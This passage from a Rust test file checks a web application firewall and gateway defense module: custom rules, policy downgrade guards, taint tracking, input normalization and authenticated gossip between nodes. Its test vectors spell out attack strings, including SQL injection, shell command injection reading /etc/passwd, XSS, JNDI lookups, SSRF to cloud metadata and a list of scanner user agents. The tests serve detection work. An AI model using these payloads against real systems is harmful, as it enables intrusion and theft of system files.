        Some("observe"),
        Some("tarpit"),
        Some("honeypot"),
        Some("block"),
    ];
    forall(
        "bug3_custom_rules_encoding_and_action_lattice",
        cases(128),
        |rng| Case {
            token: format!("zday{}", rng.ascii_string(alpha, 4, 8)),
            encoding: rng.range_u64(0, 3) as u8,
            custom_act: *rng.pick(&acts),
            with_sqli_rce: rng.bool(),
        },
        |c| {
            let encoded: String = match c.encoding {
                0 => c.token.clone(),
                1 => c.token.bytes().map(|b| format!("%{b:02x}")).collect(),
                2 => c.token.bytes().map(|b| format!("%25{b:02x}")).collect(),
                _ => c.token.bytes().map(|b| format!("&#{b};")).collect(),
            };
            let query = if c.with_sqli_rce {
                format!("p={encoded}&id=1'+UNION+SELECT+1,2--&cmd=x;/bin/sh+-c+whoami")
            } else {
                format!("p={encoded}")
            };
            let req = make_req(
                "203.0.113.30",
                "GET",
                "/api/x",
                &query,
                BTreeMap::new(),
                None,
            );
            let base_pol = full_owasp_policy(DefenseMode::Enforce);
            let base_v = crate::defense::evaluate(
                &base_pol.compile(Some("hp:80".into()), None).unwrap(),
                "r",
                &req,
                None,
                &TaintTable::new(64),
                Instant::now(),
            );
            let mut pol = base_pol;
            pol.waf.custom_rules.push(CustomRuleSpec {
                id: "cust-1".into(),
                targets: vec!["query".into()],
                pattern: c.token.clone(),
                score: 12,
                severity: Severity::High,
                case_insensitive: true,
                action: c.custom_act.map(str::to_owned),
                ..Default::default()
            });
            let v = crate::defense::evaluate(
                &pol.compile(Some("hp:80".into()), None).unwrap(),
                "r",
                &req,
                None,
                &TaintTable::new(64),
                Instant::now(),
            );
            if !v.hits.iter().any(|h| h.id == "cust-1") {
                return Err(format!(
                    "encoding={} bypassed custom rule on {query}",
                    c.encoding
                ));
            }
            if v.action < base_v.action {
                return Err(format!(
                    "custom rule downgraded action {:?} -> {:?}",
                    base_v.action, v.action
                ));
            }
            if c.with_sqli_rce && v.action != DefenseAction::Block {
                return Err(format!(
                    "SQLi+RCE downgraded to {:?} by custom action {:?}",
                    v.action, c.custom_act
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug4_downgrade_guard_catches_every_weakening_mutation() {
    forall(
        "bug4_downgrade_guard_catches_every_weakening_mutation",
        cases(128),
        |rng| rng.range_u64(0, 12) as usize,
        |&axis| {
            let mut base = full_owasp_policy(DefenseMode::Enforce);
            base.locked = true;
            base.taint.xdp_ban.enabled = true;
            base.waf.paranoia_level = 2;
            base.waf.body_inspect.mode = "full".into();
            base.waf.body_inspect.max_bytes = 65_536;
            base.waf.custom_rules.push(CustomRuleSpec {
                id: "r1".into(),
                targets: vec!["all".into()],
                pattern: "bad_tok".into(),
                score: 15,
                severity: Severity::High,
                case_insensitive: false,
                action: None,
                ..Default::default()
            });
            let mut after = base.clone();
            match axis {
                0 => after.mode = DefenseMode::Observe,
                1 => after.locked = false,
                2 => after.taint.enabled = false,
                3 => after.taint.xdp_ban.enabled = false,
                4 => after.waf.paranoia_level = 1,
                5 => after.waf.body_inspect.mode = "prefix".into(),
                6 => after.waf.body_inspect.max_bytes = 16_384,
                7 => after.waf.thresholds.block = 30,
                8 => after.taint.ban_score = 0,
                9 => after.bypass_cidrs.push("10.1.0.0/16".into()),
                10 => {
                    after.waf.rulesets.pop();
                }
                11 => after.waf.custom_rules[0].score = 5,
                _ => after.waf.exclusions.push(ExclusionSpec {
                    path_prefix: Some("/a".into()),
                    ..Default::default()
                }),
            }
            let diff = cli::diff_policies(&base, &after);
            if !diff.is_downgrade || diff.downgrade_reasons.is_empty() {
                return Err(format!("axis {axis} missed by diff_policies: {diff:?}"));
            }
            let dir = tempfile::tempdir().unwrap();
            let path = dir.path().join("p.json");
            let g_strict = WriteGuard::cli_default(false, None);
            // Initial creation (prev == None) with strict guard must succeed even with bypassCidrs/exclusions (BUG-12).
            let mut init_base = base.clone();
            init_base.bypass_cidrs.push("10.0.0.0/8".into());
            cli::apply_to_file(&path, &init_base, &g_strict, None, false, false, None)
                .map_err(|e| format!("initial creation blocked by downgrade guard: {e:#}"))?;
            // Overwrite with exact `base` using allow_downgrade=true, then test strict downgrade guard on `after`.
            let g_init = WriteGuard::cli_default(true, None);
            cli::apply_to_file(&path, &base, &g_init, None, false, true, None).unwrap();
            let err = cli::apply_to_file(&path, &after, &g_strict, None, false, false, None)
                .err()
                .map(|e| e.to_string())
                .unwrap_or_default();
            if !err.contains("DEFENSE_DOWNGRADE_FORBIDDEN") {
                return Err(format!("axis {axis} not blocked by apply_to_file: {err}"));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug5_taint_escalation_route_xdp_fail_closed_and_gw_eviction_priority() {
    #[derive(Clone, Debug)]
    struct EscCase {
        trap: u32,
        block: u32,
        ban: u32,
        score: u32,
    }
    impl Shrink for EscCase {}

    forall(
        "bug5_taint_escalation_route_xdp_and_gw_eviction",
        cases(96),
        |rng| {
            let trap = rng.range_u64(5, 14) as u32;
            let block = rng.range_u64(u64::from(trap), 20) as u32;
            let ban = rng.range_u64(u64::from(block) + 5, 50) as u32;
            let score = rng.range_u64(u64::from(block), u64::from(ban) - 1) as u32;
            EscCase {
                trap,
                block,
                ban,
                score,
            }
        },
        |c| {
            // 5a: Trapped (not Banned) IP with score >= thresholds.block MUST stay Honeypot on clean request.
            let mut pol = full_owasp_policy(DefenseMode::Enforce);
            pol.taint.trap_score = c.trap;
            pol.taint.ban_score = c.ban;
            pol.waf.thresholds.block = c.block;
            let compiled = pol.compile(Some("honeypot:8080".into()), None).unwrap();
            let tt = TaintTable::new(128);
            let now = Instant::now();
            let ip: IpAddr = "203.0.113.88".parse().unwrap();
            let u = tt.record(
                ip,
                0,
                TaintScope::Gateway,
                c.score,
                TaintLevel::Trapped,
                c.trap,
                c.ban,
                Duration::from_secs(600),
                "trap",
                now,
            );
            if u.level != TaintLevel::Trapped {
                return Err(format!("expected Trapped, got {:?}", u.level));
            }
            let clean = make_req("203.0.113.88", "GET", "/api/ok", "", BTreeMap::new(), None);
            let v = crate::defense::evaluate(&compiled, "r1", &clean, None, &tt, now);
            if v.effective_action != DefenseAction::Honeypot {
                return Err(format!(
                    "trapped IP jumped to {:?} instead of Honeypot",
                    v.effective_action
                ));
            }
            // 5b: Route scope + xdpBan.enabled MUST fail validation.
            let mut bad = pol.clone();
            bad.taint.scope = TaintScope::Route;
            bad.taint.xdp_ban.enabled = true;
            if bad.validate().is_ok() {
                return Err("route scope + xdpBan unexpectedly passed validate()".into());
            }
            Ok(())
        },
    );

    // 5c: Gateway entries survive eviction before Route entries in a saturated shard.
    forall(
        "bug5c_gw_eviction_priority",
        cases(64),
        |rng| rng.range_u64(1, 200) as usize,
        |&seed_ip| {
            let tt = TaintTable::new(128); // 2 entries per shard
            let t0 = Instant::now();
            let gw_ip = IpAddr::V4(std::net::Ipv4Addr::new(
                198,
                51,
                100,
                (seed_ip % 250 + 1) as u8,
            ));
            tt.record(
                gw_ip,
                0,
                TaintScope::Gateway,
                15,
                TaintLevel::Trapped,
                10,
                25,
                Duration::from_secs(600),
                "gw",
                t0,
            );
            let t1 = t0 + Duration::from_secs(1);
            for i in 0u32..400 {
                let rip = IpAddr::V4(std::net::Ipv4Addr::new(
                    203,
                    0,
                    (i / 250) as u8,
                    (i % 250 + 1) as u8,
                ));
                tt.record(
                    rip,
                    u64::from(i + 1),
                    TaintScope::Route,
                    10,
                    TaintLevel::Trapped,
                    10,
                    25,
                    Duration::from_secs(600),
                    "rt",
                    t1,
                );
            }
            if tt
                .lookup(gw_ip, 0, TaintScope::Gateway, false, t1)
                .is_none()
            {
                return Err(format!("Gateway entry {gw_ip} was evicted by Route flood"));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug6_normalizer_html_sqli_and_decoy_invariants() {
    use crate::defense::{deception::decoy_path_matches, waf};

    #[derive(Clone, Debug)]
    struct NormCase {
        zeros: usize,
        hex: bool,
        semi: bool,
        n: usize,
        month: usize,
        flip_mask: u64,
    }
    impl Shrink for NormCase {
        fn shrink(&self) -> Vec<Self> {
            self.zeros
                .shrink()
                .into_iter()
                .map(|zeros| Self { zeros, ..*self })
                .collect()
        }
    }

    forall(
        "bug6_normalizer_html_sqli_decoy",
        cases(256),
        |rng| NormCase {
            zeros: rng.range_usize(0, 8),
            hex: rng.bool(),
            semi: rng.bool(),
            n: rng.range_u64(1, 9999) as usize,
            month: rng.range_u64(1, 12) as usize,
            flip_mask: rng.next_u64(),
        },
        |c| {
            // 6a: '+' preserved when plus_as_space=false, decoded when true.
            let plus_str = format!("c++{}+v1", c.n);
            if waf::normalize_bounded(&plus_str, false).decoded.as_ref() != plus_str {
                return Err("plus_as_space=false corrupted '+'".into());
            }
            if waf::normalize_bounded(&plus_str, true)
                .decoded
                .contains('+')
            {
                return Err("plus_as_space=true failed to decode '+'".into());
            }
            // 6b: zero-padded & semicolon-less HTML entities decode to '<' and trigger XSS.
            let pad = "0".repeat(c.zeros);
            let sc = if c.semi { ";" } else { "" };
            let lt = if c.hex {
                format!("&#x{pad}3c{sc}")
            } else {
                format!("&#{pad}60{sc}")
            };
            let payload = format!("{lt}script>alert(1)</script>");
            let dec = waf::decode_html_entities(&payload);
            if !dec.starts_with("<script>") || waf::detect_xss(&dec).is_none() {
                return Err(format!("HTML entity XSS missed: {payload} -> {dec}"));
            }
            // 6c/6e: Date strings must NOT false-positive, while IS NOT NULL tautologies MUST trigger.
            let benign_date = format!("order {} is 2026-{:02}", c.n, c.month);
            if let Some(h) = waf::detect_sqli(&benign_date) {
                return Err(format!("SQLi FP on benign date {benign_date:?}: {h:?}"));
            }
            if waf::detect_sqli("1' IS NOT NULL--").is_none()
                || waf::detect_sqli("1' OR 1=1--").is_none()
            {
                return Err("SQLi tautology missed".into());
            }
            // 6d: decoy_path_matches is invariant under arbitrary ASCII case flips.
            let flip = |s: &str, m: u64| -> String {
                s.bytes()
                    .enumerate()
                    .map(|(i, b)| {
                        if ((m >> (i % 64)) & 1) == 1 && b.is_ascii_alphabetic() {
                            (b ^ 0x20) as char
                        } else {
                            b as char
                        }
                    })
                    .collect()
            };
            for (pat, path) in [
                ("/.env", "/.env"),
                ("/admin", "/admin/users"),
                ("/wp-admin/", "/wp-admin/login"),
                ("/backup/*", "/backup/db.sql"),
            ] {
                let (fp, fh) = (
                    flip(pat, c.flip_mask),
                    flip(path, c.flip_mask.rotate_left(7)),
                );
                if !decoy_path_matches(&fp, &fh) {
                    return Err(format!(
                        "case-flip broke decoy_path_matches({fp:?}, {fh:?})"
                    ));
                }
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug7_tarpit_gauge_raii_conservation_and_taint_eviction_metric() {
    #[derive(Clone, Debug)]
    struct Ops {
        cap: usize,
        max_per_ip: usize,
        steps: Vec<(bool, u8)>,
    }
    impl Shrink for Ops {
        fn shrink(&self) -> Vec<Self> {
            self.steps
                .shrink()
                .into_iter()
                .map(|steps| Self { steps, ..*self })
                .collect()
        }
    }
    forall(
        "bug7_tarpit_gauge_raii_conservation",
        cases(128),
        |rng| {
            let cap = rng.range_usize(1, 10);
            let max_per_ip = rng.range_usize(1, 4);
            let n = rng.range_usize(10, 60);
            let steps = (0..n)
                .map(|_| (rng.bool(), rng.range_u64(1, 6) as u8))
                .collect();
            Ops {
                cap,
                max_per_ip,
                steps,
            }
        },
        |ops| {
            let gauge = prometheus::IntGauge::new("test_tarpit_active", "t").unwrap();
            let budget = TarpitBudget::with_gauge(ops.cap, Some(gauge.clone()));
            let mut held = Vec::new();
            for &(is_acq, id) in &ops.steps {
                if is_acq {
                    let ip = IpAddr::V4(std::net::Ipv4Addr::new(203, 0, 113, id));
                    if let Some(p) = budget.try_acquire(ip, ops.max_per_ip) {
                        held.push(p);
                    }
                } else if !held.is_empty() {
                    let idx = usize::from(id) % held.len();
                    held.swap_remove(idx);
                }
                if gauge.get() as usize != budget.active_count() || budget.active_count() > ops.cap
                {
                    return Err(format!(
                        "gauge={}, active={}, cap={}",
                        gauge.get(),
                        budget.active_count(),
                        ops.cap
                    ));
                }
            }
            drop(held);
            if gauge.get() != 0 || budget.active_count() != 0 {
                return Err(format!(
                    "tarpit leak after drop: gauge={}, active={}",
                    gauge.get(),
                    budget.active_count()
                ));
            }
            Ok(())
        },
    );

    // BUG-7b: verdict.taint_evicted matches TaintTable eviction counters.
    let pol = full_owasp_policy(DefenseMode::Enforce);
    let compiled = pol.compile(Some("hp:80".into()), None).unwrap();
    let tt = TaintTable::new(64);
    let now = Instant::now();
    let mut saw_evict = 0u64;
    for i in 1u32..200 {
        let ip = format!("203.0.{}.{}", (i / 250) + 1, (i % 250) + 1);
        let req = make_req(&ip, "GET", "/.env", "", BTreeMap::new(), None);
        let v = crate::defense::evaluate(&compiled, "r1", &req, None, &tt, now);
        if v.taint_evicted.is_some() {
            saw_evict += 1;
        }
    }
    let st = tt.stats();
    assert!(saw_evict > 0 && saw_evict == st.gateway_evictions + st.route_evictions);
}

#[test]
fn prop_bug8_history_rollback_deterministic_ordering_and_symlink_rejection() {
    forall(
        "bug8_history_rollback_deterministic_lifo",
        cases(32),
        |rng| rng.range_usize(2, 6),
        |&steps| {
            let dir = tempfile::tempdir().unwrap();
            let target = dir.path().join("defense.json");
            let hist = dir.path().join("hist");
            let guard = WriteGuard::cli_default(false, Some(hist.clone()));

            let steps = steps.max(2);
            let mut shas = Vec::new();
            let mut pol = full_owasp_policy(DefenseMode::Observe);
            for i in 0..steps {
                pol.waf.thresholds.block = (20 - i as u32).max(5);
                let res = cli::apply_to_file(&target, &pol, &guard, None, false, false, None)
                    .map_err(|e| format!("apply step {i} failed: {e:#}"))?;
                shas.push(res.new_sha256);
            }
            let rb = cli::rollback_file(&target, &hist, None, &guard, None)
                .map_err(|e| format!("rollback failed: {e:#}"))?;
            let expected_prev = &shas[steps - 2];
            if rb.new_sha256 != *expected_prev {
                return Err(format!(
                    "rollback restored {}, expected immediate predecessor {expected_prev}",
                    rb.new_sha256
                ));
            }
            #[cfg(unix)]
            {
                let link_target = dir.path().join("sym.json");
                std::os::unix::fs::symlink(&target, &link_target).unwrap();
                let err = cli::apply_to_file(&link_target, &pol, &guard, None, false, false, None)
                    .err()
                    .map(|e| e.to_string())
                    .unwrap_or_default();
                if !err.contains("DEFENSE_SYMLINK_FORBIDDEN") {
                    return Err(format!("symlink target not rejected: {err}"));
                }
                let link_hist = dir.path().join("sym-hist");
                std::os::unix::fs::symlink(&hist, &link_hist).unwrap();
                let err2 = cli::rollback_file(&target, &link_hist, None, &guard, None)
                    .err()
                    .map(|e| e.to_string())
                    .unwrap_or_default();
                if !err2.contains("DEFENSE_SYMLINK_FORBIDDEN") {
                    return Err(format!("symlink history dir not rejected: {err2}"));
                }
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug9_standalone_config_enforces_parent_lock() {
    forall(
        "bug9_standalone_config_enforces_parent_lock",
        cases(32),
        |rng| (rng.range_u64(1, 2) as u8, rng.range_u64(0, 2) as u8),
        |&(parent_mode, child_attack)| {
            let dir = tempfile::tempdir().unwrap();
            let pol_path = dir.path().join("gw.json");
            let mut pol = full_owasp_policy(if parent_mode == 1 {
                DefenseMode::Observe
            } else {
                DefenseMode::Enforce
            });
            pol.locked = true;
            pol.deception.honeypot_backend = None;
            std::fs::write(&pol_path, serde_json::to_vec_pretty(&pol).unwrap()).unwrap();

            let child_dir = match child_attack {
                0 => "rgnix_defense_policy off;".to_owned(),
                1 => "rgnix_defense_mode off;".to_owned(),
                _ => {
                    if parent_mode == 2 {
                        "rgnix_defense_mode observe;".to_owned()
                    } else {
                        "rgnix_defense_mode enforce;".to_owned()
                    }
                }
            };
            let expect_fail = child_attack < 2 || parent_mode == 2;
            let conf_path = dir.path().join("rgnix.conf");
            let conf = format!(
                r#"http {{
    upstream app {{ server 127.0.0.1:18080; }}
    server {{
        listen 127.0.0.1:18000;
        rgnix_defense_policy "{}";
        location / {{
            {child_dir}
            proxy_pass http://app;
        }}
    }}
}}"#,
                pol_path.display()
            );
            std::fs::write(&conf_path, conf).unwrap();
            let compiler = Compiler::new().unwrap();
            let res = crate::config::load(&conf_path, &compiler, 1);
            if expect_fail {
                match res {
                    Err(e) if format!("{e:#}").contains("PolicyLocked") => Ok(()),
                    Err(e) => Err(format!(
                        "expected PolicyLocked for {child_dir:?}, got Err({e:#})"
                    )),
                    Ok(_) => Err(format!("expected PolicyLocked for {child_dir:?}, got Ok")),
                }
            } else {
                res.map(|_| ())
                    .map_err(|e| format!("valid stricter override failed: {e:#}"))
            }
        },
    );
}

#[test]
fn prop_inv_simd_fast_path_zero_false_negatives() {
    use crate::defense::waf::{self, BuiltinEngine, CleanMode};
    let eng = BuiltinEngine::global();

    let stage2_hits = |b: &[u8], mode: CleanMode| -> bool {
        let Ok(s) = std::str::from_utf8(b) else {
            return false;
        };
        let trunc = waf::truncate_utf8(s, waf::MAX_FIELD_BYTES);
        let plus = mode == CleanMode::Query;
        let norm = waf::normalize_bounded(trunc, plus);
        let (dec, fld) = (norm.decoded.as_ref(), norm.sql_folded.as_ref());
        if norm.double_encoded {
            return true;
        }
        if waf::detect_sqli_with_comments(fld, dec).is_some() || waf::detect_xss(dec).is_some() {
            return true;
        }
        if eng.regex_set.is_match(fld) {
            return true;
        }
        if mode == CleanMode::Query
            && b.iter().filter(|&&c| c == b'&').count() >= waf::MAX_EXTRACTED_FIELDS
        {
            return true;
        }
        false
    };

    // Part A: Exhaustive byte-alignment sweep (offsets 0..=64) for every OWASP anchor & scanner UA.
    let vectors: &[(&[u8], CleanMode)] = &[
        (b"1' OR '1'='1", CleanMode::Plain),
        (b"1/**/UNION/**/SELECT/**/1--", CleanMode::Query),
        (b"<script>alert(1)</script>", CleanMode::Json),
        (b"javascript:alert(1)", CleanMode::Plain),
        (b"../../etc/passwd", CleanMode::Plain),
        (b"; /bin/sh -c whoami", CleanMode::Header),
        (b"; cat /etc/passwd", CleanMode::Cookie),
        (b"169.254.169.254", CleanMode::Json),
        (b"${jndi:ldap://x}", CleanMode::Header),
        (b"{{a.__class__}}", CleanMode::Json),
        (b"sleep (5)", CleanMode::Header),
        (b"foo)or 1=1", CleanMode::Header),
        (b"php://filter", CleanMode::Query),
        (b"gopher://127.0.0.1", CleanMode::Query),
        (b"<!DOCTYPE x [", CleanMode::Plain),
        (b"0x7f000001", CleanMode::Query),
        (b"2130706433", CleanMode::Query),
        (b"[::1]", CleanMode::Query),
    ];
    for &(vec_bytes, mode) in vectors {
        for pad in 0..=64 {
            let mut buf = vec![b'a'; pad];
            buf.extend_from_slice(vec_bytes);
            assert!(
                !waf::is_strictly_clean(&buf, mode, eng),
                "SIMD FALSE NEGATIVE at offset {pad} mode={}: {:?}",
                mode as u8,
                String::from_utf8_lossy(&buf)
            );
        }
    }
    for ua in [
        "sqlmap/1.8",
        "Nikto/2.5",
        "nuclei",
        "Acunetix",
        "Nmap Scripting Engine",
        "ffuf/2.1",
        "feroxbuster",
        "masscan",
        " hydra/",
        "wpscan",
    ] {
        for pad in 0..=32 {
            let mut buf = vec![b'X'; pad];
            buf.extend_from_slice(ua.as_bytes());
            assert!(
                waf::ua_might_be_scanner(&buf),
                "UA3 SIMD FALSE NEGATIVE for {ua:?} at offset {pad}"
            );
            assert!(
                !waf::fast_scan_request(&[(b"/ok", CleanMode::Plain)], Some(&buf), eng),
                "fast_scan_request missed scanner UA {ua:?} at offset {pad}"
            );
        }
    }

    // Part B: Shrinking randomized fuzz proof: is_strictly_clean(b, mode) ==> !stage2_hits(b, mode).
    #[derive(Clone, Debug)]
    struct FuzzInput {
        mode_idx: u8,
        text: String,
    }
    impl Shrink for FuzzInput {
        fn shrink(&self) -> Vec<Self> {
            self.text
                .shrink()
                .into_iter()
                .map(|text| Self {
                    mode_idx: self.mode_idx,
                    text,
                })
                .collect()
        }
    }
    let frags = [
        "hello", "select", "union", " or ", " and ", "sleep", "(", ")", ";", ":", "/", ".", "-",
        "=", "&", "'", "\"", "<", ">", "{", "}", "bin", "etc", "passwd", "script", "onerror",
        "alert", "1", "0", " ", "id", "sh", "cat", "drop", "exec", "update", "data", "java",
        "eval", "document", "window", "169", "254", "ldap", "gopher", "file", "0x7f", "from",
    ];
    let modes = [
        CleanMode::Plain,
        CleanMode::Query,
        CleanMode::Json,
        CleanMode::Header,
        CleanMode::Cookie,
    ];
    forall(
        "inv_simd_fast_path_zero_false_negatives",
        cases(512),
        |rng| {
            let mode_idx = rng.range_u64(0, 4) as u8;
            let n = rng.range_usize(1, 14);
            let mut text = String::new();
            for _ in 0..n {
                text.push_str(rng.pick(&frags));
            }
            FuzzInput { mode_idx, text }
        },
        |inp| {
            let mode = modes[usize::from(inp.mode_idx)];
            if waf::is_strictly_clean(inp.text.as_bytes(), mode, eng)
                && stage2_hits(inp.text.as_bytes(), mode)
            {
                return Err(format!(
                    "SIMD FALSE NEGATIVE: mode={} text={:?} bypassed fast path but triggered Stage-2 WAF",
                    inp.mode_idx, inp.text
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_inv_taint_shard_filter_zero_false_negatives_and_capacity_bound() {
    use crate::defense::taint::is_never_tainted_ip;

    #[derive(Clone, Debug)]
    struct OpSeq {
        ops: Vec<(u8, u8, u8)>,
    }
    impl Shrink for OpSeq {
        fn shrink(&self) -> Vec<Self> {
            self.ops
                .shrink()
                .into_iter()
                .map(|ops| Self { ops })
                .collect()
        }
    }

    forall(
        "inv_taint_shard_filter_zero_false_negatives",
        cases(64),
        |rng| {
            let n = rng.range_usize(20, 80);
            let ops = (0..n)
                .map(|_| {
                    (
                        rng.range_u64(0, 4) as u8,
                        rng.range_u64(0, 15) as u8,
                        rng.range_u64(0, 3) as u8,
                    )
                })
                .collect();
            OpSeq { ops }
        },
        |seq| {
            let tt = TaintTable::new(4096);
            let mut now = Instant::now();
            let mut expected: BTreeMap<(bool, u8, u8), Instant> = BTreeMap::new();
            for &(op, ip_id, rt_id) in &seq.ops {
                let ip = IpAddr::V4(std::net::Ipv4Addr::new(203, 0, 113, ip_id + 1));
                match op {
                    0 | 1 => {
                        let is_rt = op == 1;
                        let scope = if is_rt {
                            TaintScope::Route
                        } else {
                            TaintScope::Gateway
                        };
                        let ttl = Duration::from_secs(10);
                        tt.record(
                            ip,
                            u64::from(rt_id + 1),
                            scope,
                            12,
                            TaintLevel::Trapped,
                            10,
                            25,
                            ttl,
                            "t",
                            now,
                        );
                        let key = (is_rt, ip_id, if is_rt { rt_id } else { 0 });
                        let exp = expected
                            .get(&key)
                            .copied()
                            .map_or(now + ttl, |e| e.max(now + ttl));
                        expected.insert(key, exp);
                    }
                    2 => {
                        now += Duration::from_secs(4);
                    }
                    _ => {
                        for nt in [
                            "127.0.0.1",
                            "0.0.0.0",
                            "169.254.1.1",
                            "224.0.0.1",
                            "255.255.255.255",
                            "::1",
                            "::ffff:127.0.0.1",
                        ] {
                            let nip: IpAddr = nt.parse().unwrap();
                            if !is_never_tainted_ip(nip) {
                                return Err(format!("{nt} must be never-tainted"));
                            }
                            tt.record(
                                nip,
                                0,
                                TaintScope::Gateway,
                                50,
                                TaintLevel::Banned,
                                10,
                                25,
                                Duration::from_secs(60),
                                "x",
                                now,
                            );
                            if tt.lookup(nip, 0, TaintScope::Gateway, false, now).is_some() {
                                return Err(format!("never-tainted IP {nt} entered table"));
                            }
                        }
                    }
                }
                for (&(is_rt, id, rt), &exp) in &expected {
                    let qip = IpAddr::V4(std::net::Ipv4Addr::new(203, 0, 113, id + 1));
                    let qv6 =
                        IpAddr::V6(std::net::Ipv4Addr::new(203, 0, 113, id + 1).to_ipv6_mapped());
                    let sc = if is_rt {
                        TaintScope::Route
                    } else {
                        TaintScope::Gateway
                    };
                    let r1 = tt.lookup(qip, u64::from(rt + 1), sc, false, now);
                    let r2 = tt.lookup(qv6, u64::from(rt + 1), sc, false, now);
                    if exp > now {
                        if r1.is_none() || r2.is_none() {
                            return Err(format!("ShardFilter FALSE NEGATIVE for {qip} / {qv6}"));
                        }
                    } else if r1.is_some() {
                        return Err(format!("expired entry still returned for {qip}"));
                    }
                }
                let st = tt.stats();
                if st.gateway_entries + st.route_entries > st.capacity {
                    return Err(format!("capacity overflow: {st:?}"));
                }
            }
            Ok(())
        },
    );
}

#[test]
fn prop_inv_parse_ip_fast_exact_std_equivalence() {
    use crate::defense::taint::parse_ip_fast;

    for s in [
        "2001:db8::1",
        "629::ad",
        "fe80::1",
        "::1",
        "::ffff:203.0.113.5",
        "01.2.3.4",
        "256.0.0.1",
        "198.51.100.1",
    ] {
        assert_eq!(
            parse_ip_fast(s),
            s.parse::<IpAddr>().ok(),
            "mismatch on {s:?}"
        );
    }

    forall(
        "inv_parse_ip_fast_exact_std_equivalence",
        cases(512),
        |rng| match rng.range_u64(0, 5) {
            0 => format!(
                "{}.{}.{}.{}",
                rng.range_u64(0, 255),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255)
            ),
            1 => format!(
                "0{}.{}.{}.{}",
                rng.range_u64(0, 99),
                rng.range_u64(0, 300),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255)
            ),
            2 => format!(
                "{:x}:{:x}::{:x}",
                rng.range_u64(0, 0xffff),
                rng.range_u64(0, 0xffff),
                rng.range_u64(0, 0xffff)
            ),
            3 => format!(
                "::ffff:{}.{}.{}.{}",
                rng.range_u64(0, 255),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255)
            ),
            4 => format!(
                "{}.{}.{}.{}:80",
                rng.range_u64(0, 255),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255),
                rng.range_u64(0, 255)
            ),
            _ => rng.ascii_string(b"0123456789.:abcdefABCDEF -+/", 0, 24),
        },
        |s| {
            let fast = parse_ip_fast(s);
            let std_res = s.parse::<IpAddr>().ok();
            if fast != std_res {
                return Err(format!(
                    "parse_ip_fast({s:?}) = {fast:?} != std = {std_res:?}"
                ));
            }
            Ok(())
        },
    );
}

fn make_req_raw(
    ip: &str,
    method: &str,
    path: &str,
    query: &str,
    headers: &[(&str, &str)],
    body: Option<&[u8]>,
) -> RequestData {
    RequestData {
        method: method.into(),
        host: "app.example.test".into(),
        path: path.into(),
        query: query.into(),
        headers: headers
            .iter()
            .map(|(k, v)| (k.to_ascii_lowercase(), (*v).to_owned()))
            .collect::<BTreeMap<_, _>>()
            .into(),
        remote_addr: ip.into(),
        body: body.map(|b| crate::body::BodyView {
            bytes: bytes::Bytes::copy_from_slice(b),
            complete: true,
        }),
        ..Default::default()
    }
}

#[tokio::test]
async fn two_node_udp_gossip_sync_and_tamper_replay_rejection() {
    use crate::defense::gossip::{
        DecodeError, GossipEvent, TaintGossip, decode_packet, encode_packet, now_unix_secs,
        run_gossip_loop,
    };
    use crate::defense::taint::IpKey;

    let secret = [0x42u8; 32];
    let sock_a = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let sock_b = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let addr_a = sock_a.local_addr().unwrap();
    let addr_b = sock_b.local_addr().unwrap();

    let taint_a = Arc::new(TaintTable::with_cluster_key(256, secret));
    let taint_b = Arc::new(TaintTable::with_cluster_key(256, secret));
    let (gossip_a, rx_a) = TaintGossip::prepare(addr_a, addr_a.port(), vec![addr_b], &taint_a);
    let (gossip_b, rx_b) = TaintGossip::prepare(addr_b, addr_b.port(), vec![addr_a], &taint_b);
    let (stop_tx, stop_rx_a) = tokio::sync::watch::channel(false);
    let stop_rx_b = stop_tx.subscribe();

    let task_a = tokio::spawn(run_gossip_loop(
        sock_a,
        secret,
        101,
        taint_a.clone(),
        gossip_a.peers.clone(),
        rx_a,
        None,
        stop_rx_a,
    ));
    let task_b = tokio::spawn(run_gossip_loop(
        sock_b,
        secret,
        202,
        taint_b.clone(),
        gossip_b.peers.clone(),
        rx_b,
        None,
        stop_rx_b,
    ));

    let attacker: IpAddr = "198.51.100.44".parse().unwrap();
    let now = Instant::now();
    taint_a.record(
        attacker,
        0,
        TaintScope::Gateway,
        15,
        TaintLevel::Trapped,
        10,
        25,
        Duration::from_secs(300),
        "dot-env",
        now,
    );

    // Wait for node B to converge via authenticated UDP gossip.
    let mut synced = false;
    for _ in 0..50 {
        if let Some(rec) = taint_b.lookup(attacker, 0, TaintScope::Gateway, false, Instant::now())
            && rec.level == TaintLevel::Trapped
            && rec.score >= 15
        {
            synced = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(synced, "node B must receive trapped taint via UDP gossip");

    // Tampered HMAC, wrong key, stale replay (>60s), and self-origin packets must all be rejected.
    let rogue_ip: IpAddr = "203.0.113.199".parse().unwrap();
    let now_u = now_unix_secs();
    let ev = GossipEvent::Record {
        scope: TaintScope::Gateway,
        route_hash: 0,
        ip: IpKey::from_ip(rogue_ip),
        disc: 0,
        level: TaintLevel::Banned,
        score: 99,
        ttl_secs: 600,
    };
    let mut bad_mac = encode_packet(&secret, 999, now_u, ev);
    bad_mac[24] ^= 0x01;
    assert_eq!(
        decode_packet(&secret, 202, now_u, &bad_mac),
        Err(DecodeError::InvalidMac)
    );
    let stale = encode_packet(&secret, 999, now_u - 120, ev);
    assert_eq!(
        decode_packet(&secret, 202, now_u, &stale),
        Err(DecodeError::StaleTimestamp)
    );
    let self_pkt = encode_packet(&secret, 202, now_u, ev);
    assert_eq!(
        decode_packet(&secret, 202, now_u, &self_pkt),
        Err(DecodeError::SelfOrigin)
    );
    let probe = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let _ = probe.send_to(&bad_mac, addr_b).await;
    let _ = probe.send_to(&stale, addr_b).await;
    tokio::time::sleep(Duration::from_millis(40)).await;
    assert!(
        taint_b
            .lookup(rogue_ip, 0, TaintScope::Gateway, false, Instant::now())
            .is_none(),
